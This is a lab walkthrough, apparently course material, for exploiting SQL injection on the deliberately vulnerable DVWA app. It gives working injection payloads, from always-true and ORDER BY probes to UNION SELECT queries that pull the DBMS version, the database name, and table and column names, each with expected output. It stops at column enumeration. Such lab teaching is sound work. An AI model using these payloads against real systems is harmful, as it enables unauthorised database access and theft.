# SQL-Injection
SQL injection is a common attack used by hackers to exploit SQL database-driven web applications. This type of attack involves inserting malicious SQL code or statements into an input field or URL with the goal of reveling or manipulating the database contents, causing repudiation system issues, or spoofing identities. <br>
## Part 1: Exploit an SQL Injection Vulnerability on DVWA ##
### Step 1: Prepare DVWA for SQL Injection Exploit ###
### Command ###
- Open your browser and navigate to the DVWA at http://10.6.6.13.
- Enter the credentials: admin / password.
- Set DVWA to Low Security.
*Click DVWA Security in the left pane.*
*Change the security level to Low and click Submit.*
### Step 2: Check DVWA to see if a SQL Injection Vulnerability is Present ###
- Click SQL Injection in the left pane.
- In the User ID: field type ' or 1=1 # and click Submit.
- You should receive the output shown below. The output confirms that there is a vulnerability present that permits execution of SQL statements that are entered directly into input fields. <br>

ID: ' or 1=1 # <br>
First name: admin <br>
Surname: admin <br>

ID: ' or 1=1 # <br>
First name: Gordon <br>
Surname: Brown <br>

ID: ' or 1=1 # <br>
First name: Hack <br>
Surname: Me <br>

ID: ' or 1=1 # <br>
First name: Pablo <br>
Surname: Picasso <br>

ID: ' or 1=1 # <br>
First name: Bob <br>
Surname: Smith <br>
You have entered an “always true” expression that was executed by the database server. The result is that all entries in the ID field of the database were returned.
### Step 3: Check for Number of Fields in the Query ###
In the User ID: field type 1' ORDER BY 1 # and click Submit. <br>
You should receive the following output: <br>

ID: 1' ORDER BY 1# <br>
First name: admin <br>
Surname: admin <br>

In the User ID: field type 1' ORDER BY 2 # and click Submit. <br>
You should receive the following output: <br>

ID: 1' ORDER BY 2# <br>
First name: admin <br>
Surname: admin <br>

In the User ID: field type 1' ORDER BY 3 # and click Submit. <br>
This time you should receive the error Unknown column '3' in 'order clause'. <br>

Because the third string returned an error, this tells us the query involves two fields. This is useful information to know as you continue your exploit.
### Step 4: Check for version Database Management System (DBMS) ###
In the User ID: field type 1' OR 1=1 UNION SELECT 1, VERSION()# and click Submit.

At the end of the output, you should see a result similar to the following:

<output omitted>
ID: 1' OR 1=1 UNION SELECT 1, VERSION()# <br>
First name: Pablo <br>
Surname: Picasso <br>
 
ID: 1' OR 1=1 UNION SELECT 1, VERSION()# <br>
First name: Bob <br>
Surname: Smith <br>
 
ID: 1' OR 1=1 UNION SELECT 1, VERSION()# <br>
First name: 1 <br>
Surname: 5.5.58-0+deb8u1 <br>
The output 5.5.58-0+deb8u1 indicates the DBMS is MySQL version 5.5.58 running on Debian. <br>
### Step 5: Determine the database name ###
So far you have learned that the database is vulnerable, the query involves two fields, and the DDMS is MySQL 5.5.58. <br>

Next, you will attempt obtain more schema information about the database. <br>

In the User ID: field type 1' OR 1=1 UNION SELECT 1, DATABASE()# and click Submit. <br>

At the end of the output, you should see the following result: <br>

ID: 1’ OR 1=1 UNION SELECT 1, DATABASE()# <br>
First name: 1 <br>
Surname: dvwa <br>
This means the name of the database is dvwa. <br>

### Step 6: Retrieve table Names from the dvwa database ###
In the User ID: field type: <br>
1' OR 1=1 UNION SELECT 1,table_name FROM information_schema.tables WHERE table_type='base table' AND table_schema='dvwa'# <br>
Click Submit. <br>
The output with First Name: 1 is the table information. <br>
ID: 1' OR 1=1 UNION SELECT 1, table_name FROM information_schema.tables WHERE table_type='base table' AND table_schema='dvwa' # <br>
First name: 1 <br>
Surname: guestbook <br>

ID: 1' OR 1=1 UNION SELECT 1, table_name FROM information_schema.tables WHERE table_type='base table' AND table_schema='dvwa' # <br>
First name: 1 <br>
Surname: users <br>
 ### Step 7: Retrieve column names from the users table ###
 You will now discover the field names in the users table. This will help you to find information that is useful for the pentest. <br>
In the User ID: field type: <br>
1' OR 1=1 UNION SELECT 1,column_name FROM information_schema.columns WHERE table_name='users'# <br>
Click Submit. <br>
